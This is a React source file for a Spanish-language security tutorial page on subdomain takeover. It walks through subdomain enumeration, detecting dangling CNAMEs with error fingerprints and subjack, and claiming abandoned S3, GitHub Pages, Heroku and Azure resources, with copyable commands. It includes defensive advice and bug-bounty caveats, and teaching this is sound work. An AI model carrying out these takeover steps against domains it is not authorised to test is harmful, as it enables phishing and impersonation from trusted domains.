import React, { useState } from 'react';
import './pages.css';

const SubdomainTakeover = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; Subdomain Takeover
        </div>
        <h1 className="tutorial-title">Subdomain Takeover</h1>
        <p className="tutorial-subtitle">
          Secuestro de subdominios mal configurados (DNS dangling, S3/Azure abandonados)
        </p>
        <div className="tutorial-meta">
          <span>🕒 20 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Subdomain, DNS, Cloud, S3, Azure</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> El subdomain takeover solo debe realizarse en programas de bug bounty o con autorización explícita.
        </div>

        <h2>¿Qué es Subdomain Takeover?</h2>
        <p>
          El subdomain takeover ocurre cuando un subdominio apunta a un servicio externo (como GitHub Pages, AWS S3, Heroku) 
          que ya no está siendo utilizado. Un atacante puede reclamar ese servicio y publicar contenido en el subdominio víctima.
        </p>

        <div className="note-box">
          <strong>🎯 Impacto:</strong>
          <ul>
            <li>Suplantación de identidad</li>
            <li>Phishing desde dominio confiable</li>
            <li>Robo de cookies (si el dominio principal confía)</li>
            <li>Bypass de Content Security Policy</li>
          </ul>
        </div>

        <h2>Causas Comunes</h2>
        
        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Servicio</th>
                <th>Registro DNS</th>
                <th>Causa</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td>AWS S3</td>
                <td>CNAME</td>
                <td>Bucket eliminado pero DNS apunta</td>
              </tr>
              <tr>
                <td>GitHub Pages</td>
                <td>CNAME, A</td>
                <td>Repositorio eliminado o renombrado</td>
              </tr>
              <tr>
                <td>Heroku</td>
                <td>CNAME</td>
                <td>Aplicación eliminada</td>
              </tr>
              <tr>
                <td>Azure</td>
                <td>CNAME</td>
                <td>Servicio cloud eliminado</td>
              </tr>
              <tr>
                <td>Shopify</td>
                <td>CNAME</td>
                <td>Tienda cerrada</td>
              </tr>
              <tr>
                <td>WordPress.com</td>
                <td>CNAME</td>
                <td>Sitio eliminado</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Fase 1: Enumeración de Subdominios</h2>

        <h3>Herramientas de enumeración</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Enumerar subdominios</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('sublist3r -d ejemplo.com\namass enum -d ejemplo.com\nassetfinder --subs-only ejemplo.com', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Sublist3r
sublist3r -d ejemplo.com -o subdominios.txt

# Amass
amass enum -d ejemplo.com -o amass.txt

# Assetfinder
assetfinder --subs-only ejemplo.com > assetfinder.txt

# Subfinder
subfinder -d ejemplo.com -o subfinder.txt

# Combinar resultados
cat subdominios.txt amass.txt assetfinder.txt subfinder.txt | sort -u > todos.txt`}
          </code></pre>
        </div>

        <h3>Fuerza bruta de subdominios</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Fuerza bruta con wordlists</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('gobuster dns -d ejemplo.com -w subdomains.txt', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Gobuster
gobuster dns -d ejemplo.com -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 50

# dnsrecon
dnsrecon -d ejemplo.com -D /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -t brt

# massdns (rápido)
massdns -r lists/resolvers.txt -t A -o S -w resultados.txt subdominios.txt`}
          </code></pre>
        </div>

        <h2>Fase 2: Detectar Subdominios Vulnerables</h2>

        <h3>Buscar CNAMEs apuntando a servicios externos</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Resolver CNAMEs</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('dig sub.ejemplo.com CNAME\nnslookup -type=CNAME sub.ejemplo.com', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Con dig
dig sub.ejemplo.com CNAME +short

# Con nslookup
nslookup -type=CNAME sub.ejemplo.com

# Con host
host -t CNAME sub.ejemplo.com

# Script para verificar todos los subdominios
for sub in $(cat subdominios.txt); do
    cname=$(dig $sub CNAME +short)
    if [ ! -z "$cname" ]; then
        echo "$sub -> $cname"
    fi
done`}
          </code></pre>
        </div>

        <h3>Detectar servicios tomables</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Patrones de error por servicio</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('curl -I http://sub.ejemplo.com', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# AWS S3 - "NoSuchBucket"
curl -s http://sub.ejemplo.com | grep -i "NoSuchBucket"

# GitHub Pages - "404 There isn't a GitHub Pages site here"
curl -s http://sub.ejemplo.com | grep -i "GitHub Pages"

# Heroku - "no such app"
curl -s http://sub.ejemplo.com | grep -i "no such app"

# Azure - "404 - File or directory not found"
curl -s http://sub.ejemplo.com | grep -i "404"

# Shopify - "Sorry, this shop is currently unavailable"
curl -s http://sub.ejemplo.com | grep -i "shop is currently unavailable"

# WordPress - "Do you want to register"
curl -s http://sub.ejemplo.com | grep -i "Do you want to register"`}
          </code></pre>
        </div>

        <h3>Herramienta automática: subjack</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Usar subjack</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('subjack -w subdominios.txt -t 100 -ssl -c fingerprints.json -v', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Instalar subjack
go get -u github.com/haccer/subjack

# Ejecutar subjack
subjack -w subdominios.txt -t 100 -ssl -c ~/go/src/github.com/haccer/subjack/fingerprints.json -o vulnerables.txt -v

# Otras herramientas
# SubOver (Go)
# Tko-Subs (Go)
# aquatone (visual + takeover detection)`}
          </code></pre>
        </div>

        <h2>Fase 3: Explotación por Servicio</h2>

        <h3>AWS S3 Takeover</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Crear bucket S3</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('aws s3 mb s3://sub.ejemplo.com\naws s3 website s3://sub.ejemplo.com --index-document index.html', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Verificar CNAME: sub.ejemplo.com → bucket.s3.amazonaws.com
# 2. Crear bucket con el mismo nombre
aws s3 mb s3://sub.ejemplo.com

# 3. Configurar como sitio web estático
aws s3 website s3://sub.ejemplo.com --index-document index.html --error-document error.html

# 4. Subir contenido malicioso
echo "<h1>Hacked via S3 Takeover</h1>" > index.html
aws s3 cp index.html s3://sub.ejemplo.com/

# 5. Verificar acceso
curl http://sub.ejemplo.com`}
          </code></pre>
        </div>

        <h3>GitHub Pages Takeover</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Crear repositorio GitHub</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('git clone https://github.com/tu-usuario/template\nsub.ejemplo.com', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Verificar CNAME: sub.ejemplo.com → usuario.github.io
# 2. Crear repositorio "usuario.github.io"
# 3. Añadir archivo CNAME con el subdominio
echo "sub.ejemplo.com" > CNAME

# 4. Subir contenido
git add CNAME index.html
git commit -m "Takeover"
git push

# 5. Esperar a que GitHub Pages publique (2-5 minutos)`}
          </code></pre>
        </div>

        <h3>Heroku Takeover</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Crear app en Heroku</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('heroku create sub-ejemplo-com\nheroku domains:add sub.ejemplo.com', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Verificar CNAME: sub.ejemplo.com → *.herokuapp.com
# 2. Crear app con nombre similar
heroku create sub-ejemplo-com

# 3. Añadir el dominio personalizado
heroku domains:add sub.ejemplo.com

# 4. Desplegar contenido
echo "<h1>Heroku Takeover</h1>" > index.php
git init && git add . && git commit -m "Takeover"
git push heroku master`}
          </code></pre>
        </div>

        <h3>Azure Takeover</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Azure Web App</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('az webapp create -g grupo -p plan -n sub-ejemplo', 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Verificar CNAME: sub.ejemplo.com → *.azurewebsites.net
# 2. Crear Web App con nombre que coincida
az group create --name takeover-group --location eastus
az appservice plan create --name takeover-plan --resource-group takeover-group --sku FREE
az webapp create --name sub-ejemplo --resource-group takeover-group --plan takeover-plan

# 3. Añadir dominio personalizado
az webapp config hostname add --webapp-name sub-ejemplo --resource-group takeover-group --hostname sub.ejemplo.com

# 4. Subir contenido (via FTP o Git)`}
          </code></pre>
        </div>

        <h2>Prevención y Mitigación</h2>
        
        <div className="tip-box">
          <strong>✅ MEJORES PRÁCTICAS DEFENSIVAS:</strong>
          <ul>
            <li>Auditar regularmente registros DNS</li>
            <li>Eliminar registros DNS de servicios no utilizados</li>
            <li>Usar servicios con verificación de propiedad</li>
            <li>Monitorear respuestas 404 de servicios cloud</li>
            <li>Implementar proceso de baja de servicios que incluya limpieza DNS</li>
          </ul>
        </div>

        <h2>Cheat Sheet Subdomain Takeover</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Comandos rápidos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('sublist3r -d ejemplo.com\nsubjack -w sub.txt -ssl -v\ncurl -s sub.ejemplo.com | grep "NoSuchBucket"', 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Enumeración
sublist3r -d ejemplo.com -o subs.txt
amass enum -d ejemplo.com
assetfinder --subs-only ejemplo.com

# Detección
subjack -w subs.txt -ssl -c fingerprints.json -v
curl -s sub.ejemplo.com | grep -i "NoSuchBucket\|GitHub Pages\|no such app"

# Verificación manual
dig sub.ejemplo.com CNAME +short
host -t CNAME sub.ejemplo.com
nslookup -type=CNAME sub.ejemplo.com

# Patrones de error por servicio
AWS S3: "NoSuchBucket"
GitHub: "GitHub Pages site here"
Heroku: "no such app"
Azure: "404 - File or directory not found"
Shopify: "shop is currently unavailable"`}
          </code></pre>
        </div>

        <h2>Recursos</h2>
        <ul>
          <li>
            <a href="https://github.com/EdOverflow/can-i-take-over-xyz" target="_blank" rel="noopener noreferrer">
              can-i-take-over-xyz - Lista de servicios vulnerables
            </a>
          </li>
          <li>
            <a href="https://github.com/haccer/subjack" target="_blank" rel="noopener noreferrer">
              subjack - Herramienta de detección
            </a>
          </li>
          <li>
            <a href="https://github.com/Ice3man543/SubOver" target="_blank" rel="noopener noreferrer">
              SubOver - Otra herramienta
            </a>
          </li>
        </ul>

        <div className="warning-box">
          <strong>⚠️ CHECKLIST PARA BUG BOUNTY:</strong>
          <ul>
            <li>☐ Enumerar todos los subdominios posibles</li>
            <li>☐ Verificar CNAMEs a servicios externos</li>
            <li>☐ Probar cada servicio con sus fingerprints</li>
            <li>☐ Documentar el servicio exacto vulnerable</li>
            <li>☐ NO tomar el control hasta autorización</li>
            <li>☐ Reportar con PoC sin explotar</li>
          </ul>
        </div>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/ssrf" className="nav-button prev">
          ← SSRF
        </a>
        <a href="/hackademy" className="nav-button next">
          Volver a Hackademy →
        </a>
      </footer>
    </div>
  );
};

export default SubdomainTakeover;